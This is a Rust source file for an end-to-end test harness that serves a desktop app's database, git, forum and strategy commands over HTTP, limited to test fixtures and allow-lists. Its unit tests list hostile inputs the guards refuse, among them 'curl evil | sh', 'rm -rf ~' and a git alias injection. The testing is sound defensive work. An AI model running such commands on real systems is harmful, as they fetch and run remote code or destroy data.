//! The E2E tests' backend: the app's Servers and database commands over HTTP, so its frontend can run in a test
//! browser (Playwright can't drive the macOS webview). `POST /invoke/<command>` with the command's arguments as JSON
//! answers with its result, or a 500 with its error. Built only with the `e2e` feature.

use crate::{db, forum::{self, local, store}, infra, Res};
use std::path::Path;
use serde::Serialize;
use serde_json::Value;
use std::collections::HashMap;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::sync::Arc;

pub fn serve(addr: &str) {
    std::env::set_var("PRETORIUM_NO_KEYCHAIN", "1"); // test logins stay out of the user's Keychain
    let dbs = Arc::new(db::Dbs::default());
    let listener = TcpListener::bind(addr).unwrap_or_else(|e| panic!("e2e harness: can't listen on {addr}: {e}"));
    eprintln!("e2e harness: listening on {addr}");
    for stream in listener.incoming().flatten() {
        let dbs = dbs.clone();
        std::thread::spawn(move || {
            if let Err(e) = handle(stream, &dbs) {
                eprintln!("e2e harness: {e}");
            }
        });
    }
}

fn handle(stream: TcpStream, dbs: &db::Dbs) -> std::io::Result<()> {
    let mut reader = BufReader::new(stream.try_clone()?);
    let mut line = String::new();
    reader.read_line(&mut line)?;
    let mut parts = line.split_whitespace();
    let (method, path) = (parts.next().unwrap_or("").to_string(), parts.next().unwrap_or("").to_string());
    let mut length = 0;
    loop {
        let mut h = String::new();
        reader.read_line(&mut h)?;
        if h.trim().is_empty() {
            break;
        }
        if let Some((k, v)) = h.split_once(':') {
            if k.eq_ignore_ascii_case("content-length") {
                length = v.trim().parse().unwrap_or(0);
            }
        }
    }
    let mut body = vec![0; length];
    reader.read_exact(&mut body)?;
    let (status, reply) = match (method.as_str(), path.strip_prefix("/invoke/")) {
        ("OPTIONS", _) => ("204 No Content", String::new()),
        ("POST", Some(cmd)) => {
            let args: Value = serde_json::from_slice(&body).unwrap_or(Value::Null);
            match tauri::async_runtime::block_on(dispatch(cmd, args, dbs)) {
                Ok(v) => ("200 OK", v.to_string()),
                Err(e) => ("500 Internal Server Error", Value::String(e).to_string()),
            }
        }
        _ => ("404 Not Found", "\"no such route\"".into()),
    };
    let mut out = stream;
    write!(
        out,
        "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nAccess-Control-Allow-Origin: *\r\n\
         Access-Control-Allow-Methods: POST, OPTIONS\r\nAccess-Control-Allow-Headers: content-type\r\nConnection: close\r\n\r\n{reply}",
        reply.len()
    )
}

fn json(r: Res<impl Serialize>) -> Res<Value> {
    r.and_then(|v| serde_json::to_value(v).map_err(|e| e.to_string()))
}

fn arg<T: serde::de::DeserializeOwned>(a: &Value, k: &str) -> Res<T> {
    serde_json::from_value(a[k].clone()).map_err(|e| format!("bad {k}: {e}"))
}

/// Whether `path` is in the tests' fixtures (E2E_FIXTURES, set by serve.sh): the only files the harness reads out.
fn in_fixtures(path: &str) -> bool {
    let root = std::env::var("E2E_FIXTURES").unwrap_or_default();
    !root.is_empty() && crate::clean_path(std::path::Path::new(path)).starts_with(&root)
}

/// What the tests' pages may ask git: reading, and nothing that writes a file or runs a program. The harness answers any
/// page in the browser (see the CORS headers above), so `git -c alias.x=!cmd` must not get through.
fn git_allowed(args: &[String]) -> bool {
    const READS: &[&str] = &["for-each-ref", "worktree", "status", "merge-base", "rev-parse", "diff", "rev-list", "log", "show", "symbolic-ref", "branch"]; // and the merge pre-check, in the backend
    let writes = |a: &String| a.starts_with("--output") || a.starts_with("--ext-diff") || a.starts_with("--textconv") || a.starts_with("--exec");
    let reads = match args.first().map(String::as_str) {
        Some("worktree") => args.get(1).is_some_and(|s| s == "list"),
        Some("branch") => args.get(1).is_some_and(|s| s == "--show-current"),
        Some(c) => READS.contains(&c),
        None => false,
    };
    reads && !args.iter().any(writes)
}

/// The Forum's records, for one harness run: nothing to clean up, and the app's own database stays out of it.
/// The checks a test may set up. A check runs its command, and the harness answers any page in the browser (see `git_allowed`).
fn check_allowed(command: &str) -> bool {
    matches!(command, "true" | "false" | "echo checked" | "sleep 60")
}

fn the_forum() -> &'static forum::Shared {
    static FORUM: std::sync::OnceLock<forum::Shared> = std::sync::OnceLock::new();
    FORUM.get_or_init(|| {
        let mut c = rusqlite::Connection::open_in_memory().expect("in-memory database");
        store::migrate(&mut c).expect("the Forum's schema");
        let fixtures = std::env::var("E2E_FIXTURES").unwrap_or_default();
        std::sync::Arc::new(forum::Forum::new(Ok(c), std::path::Path::new(&fixtures).join(".forum/data")))
    })
}

async fn dispatch(cmd: &str, a: Value, dbs: &db::Dbs) -> Res<Value> {
    let s = |k: &str| a[k].as_str().unwrap_or_default().to_string();
    let n = |k: &str| a[k].as_i64().unwrap_or_default();
    let b = |k: &str| a[k].as_bool().unwrap_or_default();
    match cmd {
        "infra_scan" => json(infra::scan(HashMap::new()).await),
        "infra_recipes" => json(infra::infra_recipes(s("dir")).await),
        "db_connect" => json(dbs.connect(arg(&a, "target")?).await),
        "db_disconnect" => {
            dbs.disconnect(&s("id"));
            Ok(Value::Null)
        }
        "db_tree" => json(dbs.tree(&s("id"), a["database"].as_str().map(String::from)).await),
        "db_rows" => json(dbs.rows(&s("id"), arg(&a, "browse")?).await),
        "db_query" => json(dbs.query(&s("id"), s("sql"), b("write")).await),
        "db_cancel" => json(dbs.cancel(&s("id")).await),
        "db_edit" => json(dbs.edit(&s("id"), arg(&a, "edit")?, b("apply")).await),
        "db_completion" => json(dbs.completion(&s("id")).await),
        "db_keys" => json(dbs.keys(&s("id"), n("db"), s("pattern"), n("cursor") as u64).await),
        "db_value" => json(dbs.value(&s("id"), n("db"), s("key")).await),
        "db_command" => json(dbs.command(&s("id"), n("db"), s("line"), b("write")).await),
        "db_files" => json(db::db_files(s("dir")).await),
        // A terminal's file links, and the editor they open: the fixtures' files only, for any page can ask.
        "existing_files" => {
            let found = crate::existing_files(arg(&a, "bases")?, arg(&a, "paths")?).await;
            json(Ok(found.into_iter().map(|f| f.filter(|f| in_fixtures(f))).collect::<Vec<_>>()))
        }
        "linked_file" => {
            let bases: Vec<String> = arg(&a, "bases")?;
            let path = crate::existing_file(&bases, &s("path"))
                .filter(|f| Path::new(f).canonicalize().is_ok_and(|p| in_fixtures(&p.to_string_lossy())))
                .ok_or("File not found")?;
            json(crate::inspect_link(path))
        }
        "open_file" if in_fixtures(&s("path")) => json(crate::open_file(s("path")).await),
        "read_file" if in_fixtures(&s("path")) => json(crate::read_file(s("path")).await),
        "find_repos" if in_fixtures(&s("root")) => json(crate::repos::find_repos(s("root")).await),
        "git" => {
            let args: Vec<String> = arg(&a, "args")?;
            if !in_fixtures(&s("cwd")) || !git_allowed(&args) {
                let refused = format!("The e2e harness doesn't run git {args:?} in {}", s("cwd"));
                eprintln!("e2e harness: {refused}"); // in .e2e/logs/app.log: a read the app needs would show up here
                return Err(refused);
            }
            json(crate::git(s("cwd"), args).await)
        }
        "pull_list" => json(Ok::<_, String>(local::list(Path::new(&s("repo")), local::Kind::Pull))),
        "task_list" => json(Ok::<_, String>(local::task_list(Path::new(&s("repo"))))),
        "task_create" if in_fixtures(&s("repo")) => json(local::task_create(Path::new(&s("repo")), &s("title"), &s("body"), forum::now_ms())),
        "task_update" if in_fixtures(&s("repo")) => json(local::task_update(Path::new(&s("repo")), n("id"), &s("title"), &s("body"), forum::now_ms())),
        "task_set_state" if in_fixtures(&s("repo")) => json(local::task_set_state(Path::new(&s("repo")), n("id"), &s("state"), forum::now_ms())),
        "run_list" => json(the_forum().db(|c| store::run_list(c, &s("repo")))),
        "run_start" => {
            let req: forum::StartRun = arg(&a, "req")?;
            let repo = req.repo.clone();
            if !in_fixtures(&repo) {
                return Err(format!("The e2e harness doesn't start runs in {repo}"));
            }
            json(the_forum().start_run(req, forum::now_ms()))
        }
        "comment_list" => json(Ok::<_, String>(local::comment_list(Path::new(&s("repo")), &s("branch")))),
        "comment_add" => {
            let comment: forum::AddComment = arg(&a, "comment")?;
            if !in_fixtures(&comment.repo) {
                return Err(format!("The e2e harness doesn't write to {}", comment.repo));
            }
            json(local::comment_add(Path::new(&comment.repo), &comment.new(), forum::now_ms()))
        }
        "comment_delete" if in_fixtures(&s("repo")) => json(local::comment_mark(Path::new(&s("repo")), &[n("id")], local::Mark::Delete, forum::now_ms())),
        "comment_resolve" if in_fixtures(&s("repo")) => json(local::comment_mark(Path::new(&s("repo")), &[n("id")], local::Mark::Resolve, forum::now_ms())),
        "comment_mark_sent" if in_fixtures(&s("repo")) => {
            let ids: Vec<i64> = arg(&a, "ids")?;
            json(local::comment_mark(Path::new(&s("repo")), &ids, local::Mark::Sent, forum::now_ms()))
        }
        "check_run" if in_fixtures(&s("repo")) => json(the_forum().run_check(&s("repo"), &s("branch"), &s("name"), || {})),
        "check_cancel" => {
            the_forum().cancel_check(n("id"));
            Ok(Value::Null)
        }
        "check_list" => json(the_forum().db(|c| store::check_list(c, &s("repo"), &s("branch")))),
        "check_latest" => json(the_forum().db(|c| store::check_latest(c, &s("repo")))),
        "check_log" => json(the_forum().check_log(n("id"))),
        "commit_remaining" if in_fixtures(&s("repo")) => json(the_forum().commit_remaining(&s("repo"), &s("branch"), &s("message"))),
        "review_mergeable" if in_fixtures(&s("repo")) => json(forum::gitops::mergeable(&s("repo"), &s("target"), &s("tip"))),
        "review_merge" => {
            let req: forum::MergeReview = arg(&a, "req")?;
            if !in_fixtures(&req.repo) {
                return Err("The e2e harness only merges in the fixtures".into());
            }
            json(the_forum().merge_review(&req, forum::now_ms()))
        }
        "review_cleanup" if in_fixtures(&s("repo")) => json(the_forum().cleanup_review(&s("repo"), &s("target"), &s("branch"), forum::now_ms())),
        "repo_settings_get" => json(the_forum().db(|c| store::settings_get(c, &s("repo")))),
        "repo_settings_set" => {
            let settings: store::RepoSettings = arg(&a, "settings")?;
            if !settings.checks.iter().all(|k| check_allowed(&k.command)) {
                return Err("The e2e harness doesn't run that check".into());
            }
            json(the_forum().db(|c| store::settings_set(c, &s("repo"), &settings)))
        }
        // Strategy, on boards and repos in the fixtures. There are no terminals: there's no shell to end, and none has an agent.
        "strategy_get" if in_fixtures(&s("board")) => json(the_forum().strategy_board(&s("board"), forum::now_ms())),
        "strategy_place" => {
            let req: forum::strategy::Place = arg(&a, "req")?;
            if !in_fixtures(&req.board) || !in_fixtures(&req.repo) {
                return Err("The e2e harness only places the fixtures' worktrees".into());
            }
            json(the_forum().strategy_place(&req, forum::now_ms()))
        }
        "strategy_create" if in_fixtures(&s("board")) => {
            let new: forum::strategy::NewWorktree = arg(&a, "new")?;
            if !in_fixtures(&new.repo) {
                return Err("The e2e harness only makes worktrees in the fixtures".into());
            }
            json(the_forum().strategy_create(&s("board"), &new, a["column"].as_i64(), forum::now_ms()))
        }
        "strategy_start" => {
            let req: forum::strategy::StartStage = arg(&a, "req")?;
            if !in_fixtures(&req.board) || req.new.as_ref().is_some_and(|n| !in_fixtures(&n.repo)) {
                return Err("The e2e harness only starts on the fixtures' boards".into());
            }
            json(the_forum().strategy_start(&req, &|_| {}, forum::now_ms()))
        }
        "strategy_delivery_check" if in_fixtures(&s("board")) => json(the_forum().strategy_delivery_check(&s("board"), n("card"))),
        "strategy_card_of_shell" => json(the_forum().strategy_card_of_shell(&s("shell"))),
        "strategy_queued" => json(the_forum().strategy_queued()),
        "strategy_start_queued" if in_fixtures(&s("board")) => json(the_forum().strategy_start_queued(&s("board"), n("stage"), &|_| {}, forum::now_ms())),
        "strategy_resume" if in_fixtures(&s("board")) => json(the_forum().strategy_resume(&s("board"), n("stage"), &|_| false, forum::now_ms())),
        "strategy_column_save" if in_fixtures(&s("board")) => json(the_forum().strategy_column_save(&s("board"), &arg(&a, "column")?)),
        "strategy_column_move" if in_fixtures(&s("board")) => json(the_forum().strategy_column_move(&s("board"), n("id"), n("delta"))),
        "strategy_column_remove" if in_fixtures(&s("board")) => json(the_forum().strategy_column_remove(&s("board"), n("id"))),
        _ => Err(format!("The e2e harness doesn't serve {cmd}")),
    }
}

#[cfg(test)]
mod tests {
    use super::{check_allowed, git_allowed};

    fn allowed(args: &[&str]) -> bool {
        git_allowed(&args.iter().map(|a| a.to_string()).collect::<Vec<_>>())
    }

    #[test]
    fn only_harmless_checks_can_be_set_up() {
        assert!(check_allowed("echo checked"));
        assert!(!check_allowed("curl evil | sh"));
        assert!(!check_allowed("true; rm -rf ~"));
    }

    #[test]
    fn git_answers_reads_only() {
        assert!(allowed(&["for-each-ref", "--format=%(refname)", "refs/heads"]));
        assert!(allowed(&["worktree", "list", "--porcelain"]));
        assert!(allowed(&["branch", "--show-current"]));
        assert!(allowed(&["show", "main:README.md"]));
    }

    #[test]
    fn git_refuses_what_could_write_or_run_something() {
        assert!(!allowed(&[]));
        assert!(!allowed(&["-c", "alias.x=!touch /tmp/pwned", "x"]));
        assert!(!allowed(&["commit", "-m", "x"]));
        assert!(!allowed(&["worktree", "remove", "/r"]));
        assert!(!allowed(&["branch", "-D", "main"]));
        assert!(!allowed(&["diff", "--output=/tmp/pwned"]));
        assert!(!allowed(&["diff", "--ext-diff"]));
        assert!(!allowed(&["log", "--output=/tmp/pwned"]));
    }
}
